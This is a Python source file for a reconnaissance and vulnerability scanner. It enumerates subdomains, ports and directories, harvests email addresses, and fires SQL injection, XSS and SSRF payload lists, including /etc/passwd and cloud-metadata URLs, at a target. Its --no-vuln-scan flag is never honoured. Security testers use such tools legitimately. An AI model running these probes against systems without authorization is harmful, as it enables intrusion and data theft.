#!/usr/bin/env python3
"""
███████╗██╗  ██╗ █████╗ ██████╗ ██████╗ ██╗   ██╗███████╗
██╔════╝██║  ██║██╔══██╗██╔══██╗██╔══██╗██║   ██║██╔════╝
███████╗███████║███████║██║  ██║██████╔╝██║   ██║███████╗
╚════██║██╔══██║██╔══██║██║  ██║██╔══██╗██║   ██║╚════██║
███████║██║  ██║██║  ██║██████╔╝██║  ██║╚██████╔╝███████║
╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝
ShadowRecon - All-in-One Reconnaissance & Vulnerability Scanner
"""

import os
import sys
import json
import time
import socket
import requests
import dns.resolver
import concurrent.futures
from datetime import datetime
from typing import Dict, List, Set, Optional, Tuple
from urllib.parse import urlparse, parse_qs, urljoin, urlencode
import argparse
import whois
import ssl
import subprocess
from bs4 import BeautifulSoup
import re
import ipaddress
from colorama import Fore, Style, init

# Initialize colorama
init(autoreset=True)

class ShadowRecon:
    def __init__(self, target: str, output_dir: str = "recon_output", threads: int = 50):
        self.target = target
        self.domain = self._extract_domain(target)
        self.output_dir = output_dir
        self.threads = threads
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.results = {
            'target': target,
            'domain': self.domain,
            'timestamp': datetime.now().isoformat(),
            'dns_infrastructure': {},
            'network_topology': {},
            'technologies': {},
            'exposed_assets': {},
            'identity_data': {},
            'vulnerabilities': [],
            'poc_evidence': []
        }
        
        # Create output directory
        os.makedirs(output_dir, exist_ok=True)
        
        # Common subdomains wordlist
        self.subdomains_list = [
            'www', 'mail', 'remote', 'blog', 'webmail', 'server', 'ns1', 'ns2',
            'smtp', 'secure', 'vpn', 'm', 'shop', 'ftp', 'mail2', 'dev', 'portal',
            'admin', 'api', 'staging', 'test', 'cdn', 'mobile', 'support', 'apps',
            'internal', 'auth', 'login', 'dashboard', 'beta', 'docs', 'status'
        ]
        
        # Common directories
        self.directories_list = [
            'admin', 'backup', 'wp-admin', 'login', 'dashboard', 'phpmyadmin',
            '.git', 'config', 'test', 'dev', 'staging', 'api', 'v1', 'v2',
            'uploads', 'files', 'downloads', 'temp', 'logs', 'debug', 'wp-content',
            'includes', 'scripts', 'css', 'js', 'images', 'assets'
        ]
        
        # SQL injection payloads
        self.sqli_payloads = [
            "'", '"', ';', "' OR '1'='1", '" OR "1"="1', "' OR '1'='1' --",
            '" OR "1"="1" --', "' UNION SELECT NULL--", "') OR ('1'='1",
            "admin'--", "admin' #", "' OR 1=1#", "' OR 1=1--"
        ]
        
        # XSS payloads
        self.xss_payloads = [
            '<script>alert(1)</script>',
            '<img src=x onerror=alert(1)>',
            '"><script>alert(1)</script>',
            "';alert(1)//",
            '"><img src=x onerror=alert(1)>',
            '<svg/onload=alert(1)>',
            'javascript:alert(1)'
        ]
        
        # SSRF payloads
        self.ssrf_payloads = [
            'http://127.0.0.1',
            'http://localhost',
            'http://[::1]',
            'http://169.254.169.254/latest/meta-data/',
            'file:///etc/passwd',
            'http://0.0.0.0',
            'http://2130706433'
        ]
        
    def _extract_domain(self, target: str) -> str:
        """Extract domain from URL or IP"""
        if target.startswith('http'):
            return urlparse(target).netloc
        return target.replace('www.', '')
    
    def _print_banner(self, text: str):
        """Print colorful banner"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"{Fore.YELLOW}{text.center(80)}")
        print(f"{Fore.CYAN}{'='*80}\n")
    
    def _print_success(self, text: str):
        """Print success message"""
        print(f"{Fore.GREEN}[✓] {text}")
    
    def _print_error(self, text: str):
        """Print error message"""
        print(f"{Fore.RED}[✗] {text}")
    
    def _print_info(self, text: str):
        """Print info message"""
        print(f"{Fore.BLUE}[ℹ] {text}")
    
    def _print_warning(self, text: str):
        """Print warning message"""
        print(f"{Fore.YELLOW}[⚠] {text}")
    
    def _add_poc(self, vulnerability_type: str, url: str, payload: str, evidence: str, severity: str):
        """Add proof of concept evidence"""
        poc = {
            'type': vulnerability_type,
            'url': url,
            'payload': payload,
            'evidence': evidence,
            'severity': severity,
            'timestamp': datetime.now().isoformat()
        }
        self.results['poc_evidence'].append(poc)
        self.results['vulnerabilities'].append(poc)
        self._print_warning(f"{severity} - {vulnerability_type}: {evidence[:100]}")
    
    def run_dns_reconnaissance(self):
        """Perform DNS and infrastructure reconnaissance"""
        self._print_banner("DNS & INFRASTRUCTURE RECONNAISSANCE")
        
        try:
            # WHOIS Lookup
            self._print_info("Performing WHOIS lookup...")
            w = whois.whois(self.domain)
            self.results['dns_infrastructure']['whois'] = {
                'registrar': w.registrar,
                'creation_date': str(w.creation_date),
                'expiration_date': str(w.expiration_date),
                'name_servers': w.name_servers,
                'emails': w.emails,
                'org': w.org,
                'country': w.country
            }
            self._print_success(f"WHOIS: {w.registrar} | Created: {w.creation_date}")
            
        except Exception as e:
            self._print_error(f"WHOIS lookup failed: {e}")
        
        try:
            # DNS Records
            record_types = ['A', 'AAAA', 'MX', 'NS', 'TXT', 'SOA', 'CNAME', 'SPF', 'DMARC']
            dns_records = {}
            
            for record_type in record_types:
                try:
                    answers = dns.resolver.resolve(self.domain, record_type)
                    dns_records[record_type] = [str(rdata) for rdata in answers]
                    self._print_success(f"{record_type} Records: {len(dns_records[record_type])} found")
                except:
                    pass
            
            self.results['dns_infrastructure']['dns_records'] = dns_records
            
            # Mail servers from MX records
            if 'MX' in dns_records:
                self.results['dns_infrastructure']['mail_servers'] = dns_records['MX']
                
        except Exception as e:
            self._print_error(f"DNS enumeration failed: {e}")
        
        try:
            # Subdomain enumeration
            self._print_info("Enumerating subdomains...")
            subdomains = set()
            
            with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as executor:
                futures = {executor.submit(self._check_subdomain, sub): sub for sub in self.subdomains_list}
                
                for future in concurrent.futures.as_completed(futures):
                    result = future.result()
                    if result:
                        subdomains.add(result)
                        self._print_success(f"Subdomain found: {result}")
            
            self.results['dns_infrastructure']['subdomains'] = list(subdomains)
            
        except Exception as e:
            self._print_error(f"Subdomain enumeration failed: {e}")
    
    def _check_subdomain(self, subdomain: str) -> Optional[str]:
        """Check if subdomain exists"""
        full_domain = f"{subdomain}.{self.domain}"
        try:
            socket.gethostbyname(full_domain)
            return full_domain
        except:
            return None
    
    def run_network_scanning(self):
        """Perform network scanning and topology mapping"""
        self._print_banner("NETWORK & TOPOLOGY SCANNING")
        
        try:
            # Get IP addresses
            ip_addresses = []
            try:
                answers = dns.resolver.resolve(self.domain, 'A')
                ip_addresses = [str(rdata) for rdata in answers]
            except:
                pass
            
            if ip_addresses:
                self.results['network_topology']['ip_addresses'] = ip_addresses
                self._print_success(f"IP Addresses: {', '.join(ip_addresses)}")
                
                # Port scanning (common ports)
                for ip in ip_addresses:
                    self._print_info(f"Scanning ports on {ip}...")
                    open_ports = self._scan_ports(ip)
                    if open_ports:
                        self.results['network_topology'][f'open_ports_{ip}'] = open_ports
                        
            # Traceroute
            if ip_addresses:
                self._print_info(f"Performing traceroute to {ip_addresses[0]}...")
                trace_result = self._traceroute(ip_addresses[0])
                self.results['network_topology']['traceroute'] = trace_result
                
        except Exception as e:
            self._print_error(f"Network scanning failed: {e}")
    
    def _scan_ports(self, ip: str) -> List[Dict]:
        """Scan common ports"""
        common_ports = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 
                       993, 995, 1723, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 27017]
        open_ports = []
        
        for port in common_ports:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                result = sock.connect_ex((ip, port))
                if result == 0:
                    service = socket.getservbyport(port) if port < 1024 else "unknown"
                    open_ports.append({'port': port, 'service': service})
                    self._print_success(f"Port {port} ({service}) - OPEN")
                sock.close()
            except:
                pass
        
        return open_ports
    
    def _traceroute(self, ip: str) -> List[str]:
        """Simple traceroute implementation"""
        hops = []
        try:
            import subprocess
            result = subprocess.run(['traceroute', '-n', '-m', '15', ip], 
                                   capture_output=True, text=True, timeout=30)
            hops = result.stdout.split('\n')
        except:
            pass
        return hops
    
    def run_technology_detection(self, urls_to_check: List[str] = None):
        """Detect technologies and services"""
        self._print_banner("TECHNOLOGY & SERVICE DETECTION")
        
        urls = urls_to_check or [f"https://{self.domain}", f"http://{self.domain}"]
        
        for url in urls:
            try:
                self._print_info(f"Analyzing technologies on {url}")
                response = self.session.get(url, timeout=10, verify=False, allow_redirects=True)
                
                headers = dict(response.headers)
                technologies = {
                    'url': url,
                    'status_code': response.status_code,
                    'server': headers.get('Server', 'Unknown'),
                    'powered_by': headers.get('X-Powered-By', 'Unknown'),
                    'content_type': headers.get('Content-Type', 'Unknown')
                }
                
                # Detect web frameworks
                if 'wp-content' in response.text.lower():
                    technologies['cms'] = 'WordPress'
                    self._print_success("WordPress detected")
                    
                if 'drupal' in response.text.lower():
                    technologies['cms'] = 'Drupal'
                    self._print_success("Drupal detected")
                    
                if 'laravel' in response.text.lower() or 'laravel_session' in response.headers.get('Set-Cookie', ''):
                    technologies['framework'] = 'Laravel'
                    self._print_success("Laravel detected")
                
                # Load balancer detection
                lb_headers = ['X-Forwarded-For', 'X-LB', 'CF-Ray', 'X-CDN']
                for header in lb_headers:
                    if header in headers:
                        if 'load_balancers' not in technologies:
                            technologies['load_balancers'] = []
                        technologies['load_balancers'].append(header)
                        self._print_success(f"Load balancer header detected: {header}")
                
                self.results['technologies'][url] = technologies
                
                # Extract links and forms for vulnerability testing
                soup = BeautifulSoup(response.text, 'html.parser')
                links = [a.get('href') for a in soup.find_all('a') if a.get('href')]
                forms = soup.find_all('form')
                
                if links:
                    self.results['technologies'][f'{url}_links'] = links[:20]  # Limit to 20 links
                    
            except Exception as e:
                self._print_error(f"Technology detection failed for {url}: {e}")
    
    def run_exposed_asset_discovery(self):
        """Discover exposed assets and hidden directories"""
        self._print_banner("EXPOSED ASSET DISCOVERY")
        
        base_urls = [f"https://{self.domain}", f"http://{self.domain}"]
        
        for base_url in base_urls:
            self._print_info(f"Scanning directories on {base_url}")
            exposed = []
            
            with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as executor:
                futures = {executor.submit(self._check_directory, base_url, dir_name): dir_name 
                          for dir_name in self.directories_list}
                
                for future in concurrent.futures.as_completed(futures):
                    result = future.result()
                    if result:
                        exposed.append(result)
                        self._print_warning(f"Exposed: {result['url']} [{result['status']}]")
            
            self.results['exposed_assets'][f'{base_url}_directories'] = exposed
            
            # Check for .git exposure
            git_url = f"{base_url}/.git/HEAD"
            try:
                response = self.session.get(git_url, timeout=5, verify=False)
                if response.status_code == 200 and 'ref:' in response.text:
                    self._print_warning("GIT REPOSITORY EXPOSED!")
                    self._add_poc('Exposed Assets', git_url, 'N/A', 
                                'Git repository is publicly accessible', 'CRITICAL')
            except:
                pass
    
    def _check_directory(self, base_url: str, directory: str) -> Optional[Dict]:
        """Check if directory exists"""
        url = f"{base_url}/{directory}/"
        try:
            response = self.session.get(url, timeout=5, verify=False, allow_redirects=False)
            if response.status_code in [200, 301, 302, 403]:
                return {
                    'url': url,
                    'status': response.status_code,
                    'content_length': len(response.content)
                }
        except:
            pass
        return None
    
    def run_identity_reconnaissance(self):
        """Collect identity and employee data"""
        self._print_banner("IDENTITY & SOCIAL MEDIA RECONNAISSANCE")
        
        identity_data = {}
        
        # Email format detection
        common_formats = [
            f"{{first}}.{{last}}@{self.domain}",
            f"{{first}}_{{last}}@{self.domain}",
            f"{{first}}{{last}}@{self.domain}",
            f"{{first}}@{self.domain}",
            f"{{last}}@{self.domain}"
        ]
        identity_data['email_formats'] = common_formats
        self._print_info(f"Possible email formats: {', '.join(common_formats)}")
        
        # Search for employees on LinkedIn (simulated)
        linkedin_url = f"https://www.linkedin.com/company/{self.domain}/people/"
        identity_data['linkedin'] = linkedin_url
        self._print_info(f"Potential LinkedIn URL: {linkedin_url}")
        
        # GitHub code search
        github_search = f"https://github.com/search?q=%22{self.domain}%22&type=code"
        identity_data['github_search'] = github_search
        self._print_info(f"GitHub code search: {github_search}")
        
        # Email harvesting from web pages
        try:
            response = self.session.get(f"https://{self.domain}", timeout=10, verify=False)
            emails = re.findall(r'[a-zA-Z0-9._%+-]+@' + re.escape(self.domain), response.text)
            if emails:
                identity_data['discovered_emails'] = list(set(emails))
                self._print_success(f"Found {len(emails)} email addresses")
        except:
            pass
        
        self.results['identity_data'] = identity_data
    
    def run_vulnerability_scanning(self):
        """Perform vulnerability scanning with POC"""
        self._print_banner("VULNERABILITY SCANNING & POC GENERATION")
        
        urls_to_test = [f"https://{self.domain}", f"http://{self.domain}"]
        
        for url in urls_to_test:
            try:
                # Get initial response to find parameters
                response = self.session.get(url, timeout=10, verify=False)
                soup = BeautifulSoup(response.text, 'html.parser')
                forms = soup.find_all('form')
                
                # Test forms for injection
                for form in forms:
                    self._test_form_vulnerabilities(url, form)
                    
                # Test URL parameters
                self._test_url_parameters(url)
                
                # Test for SSRF
                self._test_ssrf_vulnerabilities(url, soup)
                
                # Test CORS
                self._test_cors_configuration(url)
                
                # Check security misconfigurations
                self._check_security_misconfigurations(url, response)
                
            except Exception as e:
                self._print_error(f"Vulnerability scanning failed for {url}: {e}")
    
    def _test_form_vulnerabilities(self, base_url: str, form):
        """Test form for various vulnerabilities"""
        action = form.get('action', '')
        method = form.get('method', 'get').lower()
        inputs = form.find_all('input')
        
        form_url = urljoin(base_url, action) if action else base_url
        
        # Extract input names
        input_names = [inp.get('name') for inp in inputs if inp.get('name')]
        
        for name in input_names:
            # Test SQL Injection
            for payload in self.sqli_payloads:
                data = {name: payload}
                try:
                    if method == 'post':
                        response = self.session.post(form_url, data=data, timeout=5, verify=False)
                    else:
                        response = self.session.get(form_url, params=data, timeout=5, verify=False)
                    
                    if self._detect_sql_error(response):
                        self._add_poc('SQL Injection', form_url, payload, 
                                    f'SQL error detected in parameter: {name}', 'CRITICAL')
                        break
                        
                except:
                    pass
            
            # Test XSS
            for payload in self.xss_payloads:
                data = {name: payload}
                try:
                    if method == 'post':
                        response = self.session.post(form_url, data=data, timeout=5, verify=False)
                    else:
                        response = self.session.get(form_url, params=data, timeout=5, verify=False)
                    
                    if payload in response.text:
                        self._add_poc('XSS', form_url, payload, 
                                    f'Reflected XSS in parameter: {name}', 'HIGH')
                        break
                        
                except:
                    pass
    
    def _test_url_parameters(self, url: str):
        """Test URL parameters for vulnerabilities"""
        parsed = urlparse(url)
        if parsed.query:
            params = parse_qs(parsed.query)
            
            for param_name in params:
                for payload in self.sqli_payloads[:3]:  # Test first 3 payloads
                    test_url = url.replace(f"{param_name}={params[param_name][0]}", 
                                         f"{param_name}={payload}")
                    try:
                        response = self.session.get(test_url, timeout=5, verify=False)
                        if self._detect_sql_error(response):
                            self._add_poc('SQL Injection', test_url, payload, 
                                        f'SQL error in URL parameter: {param_name}', 'CRITICAL')
                            break
                    except:
                        pass
    
    def _test_ssrf_vulnerabilities(self, url: str, soup):
        """Test for SSRF vulnerabilities"""
        # Find parameters that accept URLs
        potential_params = ['url', 'redirect', 'path', 'file', 'document', 'folder', 'root',
                          'path', 'src', 'href', 'action', 'link', 'uri']
        
        links = soup.find_all('a', href=True)
        for link in links:
            href = link['href']
            for param in potential_params:
                if param in href.lower():
                    for payload in self.ssrf_payloads[:2]:
                        ssrf_url = f"{url}?{param}={payload}"
                        try:
                            response = self.session.get(ssrf_url, timeout=5, verify=False)
                            if response.status_code == 200 and len(response.text) > 100:
                                self._add_poc('SSRF', ssrf_url, payload, 
                                            f'Potential SSRF in parameter: {param}', 'HIGH')
                        except:
                            pass
    
    def _test_cors_configuration(self, url: str):
        """Test CORS misconfigurations"""
        test_origins = ['https://evil.com', 'null', f'https://not{self.domain}']
        
        for origin in test_origins:
            headers = {'Origin': origin}
            try:
                response = self.session.get(url, headers=headers, timeout=5, verify=False)
                aca_origin = response.headers.get('Access-Control-Allow-Origin', '')
                aca_credentials = response.headers.get('Access-Control-Allow-Credentials', '')
                
                if aca_origin == origin or aca_origin == '*':
                    self._add_poc('CORS Misconfiguration', url, origin,
                                f'CORS allows origin: {origin} | Credentials: {aca_credentials}', 'MEDIUM')
                    
            except:
                pass
    
    def _check_security_misconfigurations(self, url: str, response):
        """Check for security misconfigurations"""
        headers = response.headers
        
        # Check for directory listing
        if 'Index of' in response.text:
            self._add_poc('Security Misconfiguration', url, 'N/A',
                         'Directory listing is enabled', 'MEDIUM')
        
        # Check for debug endpoints
        debug_paths = ['/debug', '/test', '/dev', '/staging', '/phpinfo.php']
        for path in debug_paths:
            try:
                debug_url = f"{url}{path}"
                resp = self.session.get(debug_url, timeout=5, verify=False)
                if resp.status_code == 200:
                    self._add_poc('Security Misconfiguration', debug_url, 'N/A',
                                f'Debug endpoint exposed: {path}', 'MEDIUM')
            except:
                pass
        
        # Check for information disclosure in headers
        sensitive_headers = ['Server', 'X-Powered-By', 'X-AspNet-Version', 'X-AspNetMvc-Version']
        for header in sensitive_headers:
            if header in headers:
                self._add_poc('Information Disclosure', url, 'N/A',
                            f'Sensitive header exposed: {header} = {headers[header]}', 'LOW')
    
    def _detect_sql_error(self, response) -> bool:
        """Detect SQL errors in response"""
        sql_errors = [
            'SQL syntax',
            'mysql_fetch',
            'ORA-',
            'PostgreSQL',
            'SQLite',
            'Microsoft OLE DB',
            'ODBC',
            'syntax error',
            'unclosed quotation mark',
            'You have an error in your SQL'
        ]
        
        response_text = response.text.lower()
        for error in sql_errors:
            if error.lower() in response_text:
                return True
        return False
    
    def generate_report(self):
        """Generate comprehensive report"""
        self._print_banner("GENERATING REPORT")
        
        # Save JSON report
        json_path = os.path.join(self.output_dir, 'recon_results.json')
        with open(json_path, 'w') as f:
            json.dump(self.results, f, indent=4)
        self._print_success(f"JSON report saved: {json_path}")
        
        # Generate HTML report
        html_path = os.path.join(self.output_dir, 'recon_report.html')
        self._generate_html_report(html_path)
        self._print_success(f"HTML report saved: {html_path}")
        
        # Print summary
        self._print_summary()
    
    def _generate_html_report(self, html_path: str):
        """Generate HTML report with POC evidence"""
        html_content = f"""
        <!DOCTYPE html>
        <html>
        <head>
            <title>ShadowRecon Report - {self.target}</title>
            <style>
                body {{ font-family: Arial, sans-serif; margin: 20px; background: #1a1a1a; color: #fff; }}
                .container {{ max-width: 1200px; margin: 0 auto; }}
                .section {{ background: #2d2d2d; padding: 20px; margin: 20px 0; border-radius: 5px; }}
                .critical {{ color: #ff0000; font-weight: bold; }}
                .high {{ color: #ff6600; font-weight: bold; }}
                .medium {{ color: #ffcc00; }}
                .low {{ color: #00ff00; }}
                table {{ width: 100%; border-collapse: collapse; margin: 10px 0; }}
                th, td {{ padding: 10px; text-align: left; border: 1px solid #444; }}
                th {{ background: #444; }}
                .poc {{ background: #333; padding: 10px; margin: 10px 0; border-left: 4px solid #ff0000; }}
            </style>
        </head>
        <body>
            <div class="container">
                <h1>🔍 ShadowRecon Report</h1>
                <p><strong>Target:</strong> {self.target}</p>
                <p><strong>Date:</strong> {self.results['timestamp']}</p>
                
                <div class="section">
                    <h2>📊 Summary</h2>
                    <p>Total Vulnerabilities Found: {len(self.results['vulnerabilities'])}</p>
                    <p>Subdomains Discovered: {len(self.results['dns_infrastructure'].get('subdomains', []))}</p>
                    <p>Open Ports: {sum(len(ports) for key, ports in self.results['network_topology'].items() if 'open_ports' in key)}</p>
                </div>
                
                <div class="section">
                    <h2>🚨 Proof of Concept Evidence</h2>
        """
        
        # Add POC evidence
        for poc in self.results['poc_evidence']:
            severity_class = poc['severity'].lower()
            html_content += f"""
                    <div class="poc">
                        <h3 class="{severity_class}">{poc['severity']} - {poc['type']}</h3>
                        <p><strong>URL:</strong> {poc['url']}</p>
                        <p><strong>Payload:</strong> {poc['payload']}</p>
                        <p><strong>Evidence:</strong> {poc['evidence']}</p>
                    </div>
            """
        
        # DNS Information
        html_content += """
                <div class="section">
                    <h2>🌐 DNS Infrastructure</h2>
                    <table>
                        <tr><th>Type</th><th>Records</th></tr>
        """
        
        dns_records = self.results['dns_infrastructure'].get('dns_records', {})
        for record_type, records in dns_records.items():
            html_content += f"<tr><td>{record_type}</td><td>{', '.join(records[:5])}</td></tr>"
        
        html_content += """
                    </table>
                </div>
                
                <div class="section">
                    <h2>👥 Identity Data</h2>
        """
        
        identity = self.results.get('identity_data', {})
        for key, value in identity.items():
            html_content += f"<p><strong>{key}:</strong> {value}</p>"
        
        html_content += """
                </div>
            </div>
        </body>
        </html>
        """
        
        with open(html_path, 'w') as f:
            f.write(html_content)
    
    def _print_summary(self):
        """Print scan summary"""
        self._print_banner("SCAN SUMMARY")
        
        vulns = self.results['vulnerabilities']
        subdomains = self.results['dns_infrastructure'].get('subdomains', [])
        
        print(f"{Fore.GREEN}Total Vulnerabilities: {len(vulns)}")
        print(f"{Fore.YELLOW}Critical: {len([v for v in vulns if v['severity'] == 'CRITICAL'])}")
        print(f"{Fore.RED}High: {len([v for v in vulns if v['severity'] == 'HIGH'])}")
        print(f"{Fore.YELLOW}Medium: {len([v for v in vulns if v['severity'] == 'MEDIUM'])}")
        print(f"{Fore.BLUE}Low: {len([v for v in vulns if v['severity'] == 'LOW'])}")
        print(f"{Fore.CYAN}Subdomains Found: {len(subdomains)}")
        print(f"{Fore.MAGENTA}Exposed Assets: {len(self.results.get('exposed_assets', {}))}")
        
        if vulns:
            print(f"\n{Fore.RED}TOP VULNERABILITIES:")
            for i, vuln in enumerate(vulns[:5], 1):
                print(f"{i}. [{vuln['severity']}] {vuln['type']} - {vuln['url']}")
    
    def run_full_scan(self):
        """Run complete reconnaissance and vulnerability scan"""
        self._print_banner(f"SHADOWRECON - TARGET: {self.target}")
        
        print(f"{Fore.YELLOW}[!] DISCLAIMER: Use this tool only on systems you own or have permission to test!")
        print(f"{Fore.YELLOW}[!] Ensure you have proper authorization before scanning.\n")
        
        # Sleep to show disclaimer
        time.sleep(2)
        
        scan_modules = [
            ('DNS Reconnaissance', self.run_dns_reconnaissance),
            ('Network Scanning', self.run_network_scanning),
            ('Technology Detection', self.run_technology_detection),
            ('Exposed Asset Discovery', self.run_exposed_asset_discovery),
            ('Identity Reconnaissance', self.run_identity_reconnaissance),
            ('Vulnerability Scanning', self.run_vulnerability_scanning),
        ]
        
        for module_name, module_func in scan_modules:
            start_time = time.time()
            module_func()
            elapsed = time.time() - start_time
            print(f"{Fore.MAGENTA}[{module_name}] completed in {elapsed:.2f}s\n")
        
        self.generate_report()
        
        print(f"\n{Fore.GREEN}{'='*80}")
        print(f"{Fore.GREEN}SCAN COMPLETE! All results saved in: {self.output_dir}")
        print(f"{Fore.GREEN}{'='*80}\n")

def main():
    parser = argparse.ArgumentParser(
        description='ShadowRecon - All-in-One Reconnaissance & Vulnerability Scanner',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python shadowrecon.py example.com
  python shadowrecon.py https://example.com -o results -t 100
  python shadowrecon.py example.com --no-vuln-scan
        """
    )
    
    parser.add_argument('target', help='Target domain or URL to scan')
    parser.add_argument('-o', '--output', default='recon_output', help='Output directory (default: recon_output)')
    parser.add_argument('-t', '--threads', type=int, default=50, help='Number of threads (default: 50)')
    parser.add_argument('--no-vuln-scan', action='store_true', help='Skip vulnerability scanning')
    
    args = parser.parse_args()
    
    # Suppress SSL warnings
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    scanner = ShadowRecon(args.target, args.output, args.threads)
    
    try:
        scanner.run_full_scan()
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Scan interrupted by user. Generating partial report...")
        scanner.generate_report()
        sys.exit(0)
    except Exception as e:
        print(f"\n{Fore.RED}[!] Fatal error: {e}")
        scanner.generate_report()
        sys.exit(1)

if __name__ == '__main__':
    main()
